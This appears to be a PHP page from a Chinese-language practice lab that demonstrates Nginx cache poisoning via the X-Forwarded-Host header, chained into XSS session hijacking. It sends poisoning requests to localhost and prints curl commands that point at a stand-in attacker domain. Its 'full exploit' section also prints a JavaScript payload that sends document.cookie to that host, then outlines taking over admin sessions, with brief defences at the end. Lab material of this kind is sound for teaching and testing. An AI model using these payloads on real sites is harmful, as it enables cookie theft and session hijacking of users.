<?php
session_start();
require_once 'config.php';

$action_result = '';
$exp_command = '';
$cache_status = '';

// 处理攻击执行请求
if (isset($_GET['action'])) {
    switch ($_GET['action']) {
        case 'probe':
            // 探测缓存是否工作
            $ch = curl_init('http://localhost/webcache/');
            curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
            curl_setopt($ch, CURLOPT_HEADER, true);
            $resp = curl_exec($ch);
            curl_close($ch);
            if (preg_match('/X-Cache-Status:\s*(\S+)/i', $resp, $m)) {
                $cache_status = "缓存状态: " . $m[1];
            } else {
                $cache_status = "未检测到缓存头";
            }
            $action_result = "✅ 缓存探测完成";
            break;

        case 'poison':
            // 模拟缓存投毒
            $poison_host = "恶意服务器.com";
            $ch = curl_init('http://localhost/webcache/');
            curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
            curl_setopt($ch, CURLOPT_HTTPHEADER, ["X-Forwarded-Host: $poison_host"]);
            $resp = curl_exec($ch);
            curl_close($ch);
            
            // 再次请求确认被缓存
            $ch2 = curl_init('http://localhost/webcache/');
            curl_setopt($ch2, CURLOPT_RETURNTRANSFER, true);
            curl_setopt($ch2, CURLOPT_HEADER, true);
            $resp2 = curl_exec($ch2);
            curl_close($ch2);
            if (preg_match('/X-Cache-Status:\s*(\S+)/i', $resp2, $m)) {
                $cache_status = "第二次请求缓存状态: " . $m[1];
            }
            
            $action_result = "✅ 缓存投毒完成！X-Forwarded-Host → {$poison_host}";
            break;

        case 'check_poison':
            // 验证投毒效果
            $ch = curl_init('http://localhost/webcache/');
            curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
            curl_setopt($ch, CURLOPT_HEADER, true);
            $resp = curl_exec($ch);
            curl_close($ch);
            
            if (preg_match('/X-Cache-Status:\s*(\S+)/i', $resp, $m)) {
                $cache_status = "缓存状态: {$m[1]}";
                if (strtoupper($m[1]) === 'HIT') {
                    $action_result = "✅ 缓存命中！所有用户正在使用被投毒的缓存页面";
                } else {
                    $action_result = "⏳ 缓存未命中，再发一次请求触发缓存";
                }
            }
            break;
    }
}
?>
<!DOCTYPE html>
<html lang="zh-CN">
<head><meta charset="UTF-8"><title>🔀+📜 缓存投毒→XSS会话劫持 - 靶场</title>
<style>body{font-family:'Microsoft YaHei',sans-serif;background:#0a0e17;color:#e0e0e0;padding:20px;}.container{max-width:1000px;margin:0 auto;}h1{color:#00ff88;border-bottom:2px solid #00ff88;padding-bottom:10px;}.card{background:#121826;padding:20px;border-radius:10px;margin:20px 0;border:1px solid #1e2a45;}.step-card{background:#1a1a2e;border-left:4px solid #ffaa00;padding:15px;margin:15px 0;border-radius:0 8px 8px 0;}.btn{padding:8px 16px;border-radius:5px;text-decoration:none;color:#111;font-weight:bold;display:inline-block;margin:5px;}.btn-green{background:#00ff88;}.btn-blue{background:#4488ff;color:#fff;}.btn-red{background:#ff4444;color:#fff;}.btn-purple{background:#9944ff;color:#fff;}pre{background:#0a0e17;padding:10px;border-radius:5px;overflow-x:auto;font-size:13px;}code{background:#1e2a45;padding:2px 6px;border-radius:3px;}.result{background:#0a0e17;padding:12px;border-radius:5px;margin:10px 0;}</style>
</head>
<body>
<div class="container">
    <h1>🔀 + 📜 缓存投毒 → XSS会话劫持</h1>

    <div class="card">
        <h3>📖 攻击原理</h3>
        <p>利用Nginx缓存配置漏洞（未将请求头纳入缓存键），通过<code>X-Forwarded-Host</code>头部投毒。</p>
        <p>当Nginx缓存了包含恶意外链的页面后，所有访问该页面的用户都会加载攻击者的JS脚本。</p>
    </div>

    <!-- 分步执行 -->
    <div class="step-card">
        <h3>🅰️ 步骤1: 探测缓存层</h3>
        <p>先确认Nginx缓存层是否工作</p>
        <a href="?action=probe" class="btn btn-blue">🔍 探测缓存</a>
        <?php if ($cache_status): ?><div class="result"><?= $cache_status ?></div><?php endif; ?>
        <?php if ($action_result && $_GET['action']=='probe'): ?><div class="result"><?= $action_result ?></div><?php endif; ?>
    </div>

    <div class="step-card">
        <h3>🅱️ 步骤2: 执行缓存投毒</h3>
        <p>发送带有恶意 <code>X-Forwarded-Host</code> 头的请求，污染Nginx缓存</p>
        <a href="?action=poison" class="btn btn-red">☣️ 投毒缓存</a>
        <?php if ($action_result && $_GET['action']=='poison'): ?><div class="result"><?= $action_result ?><br><?= $cache_status ?></div><?php endif; ?>
        <div class="result" style="margin-top:10px;">
            <p><strong>等价的curl命令：</strong></p>
            <pre>curl -H "X-Forwarded-Host: 恶意服务器.com" http://localhost/webcache/
# 第二次请求（命中缓存）：
curl -I http://localhost/webcache/
# 查看 X-Cache-Status 是否为 HIT</pre>
        </div>
    </div>

    <div class="step-card">
        <h3>🅲 步骤3: 验证投毒结果</h3>
        <p>普通用户访问时，检查是否命中被投毒的缓存</p>
        <a href="?action=check_poison" class="btn btn-purple">🔎 验证缓存</a>
        <?php if ($action_result && $_GET['action']=='check_poison'): ?><div class="result"><?= $action_result ?><br><?= $cache_status ?></div><?php endif; ?>
    </div>

    <div class="card">
        <h3>💥 完整的EXP</h3>
        <pre>
# 1. 用X-Forwarded-Host投毒
curl -H "X-Forwarded-Host: 攻击者.com" http://localhost/webcache/

# 2. 投毒页面中的img/script标签都会指向攻击者.com
#    如果攻击者.com 提供恶意的 JS：
#    http://攻击者.com/assets/steal.js
#    steal.js 内容：
document.write('&lt;img src="http://攻击者.com/steal?cookie="+document.cookie&gt;')

# 3. 后续所有访问 localhost/webcache/ 的用户都会加载这个恶意JS
# 4. 攻击者拿到所有用户的Cookie → Session劫持
# 5. 用劫持的Session访问 /admin/ → 管理员权限</pre>
    </div>

    <div class="card">
        <h3>🛡️ 防御</h3>
        <ul><li>将所有可能影响响应的请求头加入缓存键</li><li>不要信任X-Forwarded-Host</li><li>使用缓存摘要技术验证响应完整性</li></ul>
    </div>

    <p><a href="../" style="color:#4488ff;">← 返回首页</a></p>
</div>
</body>
</html>
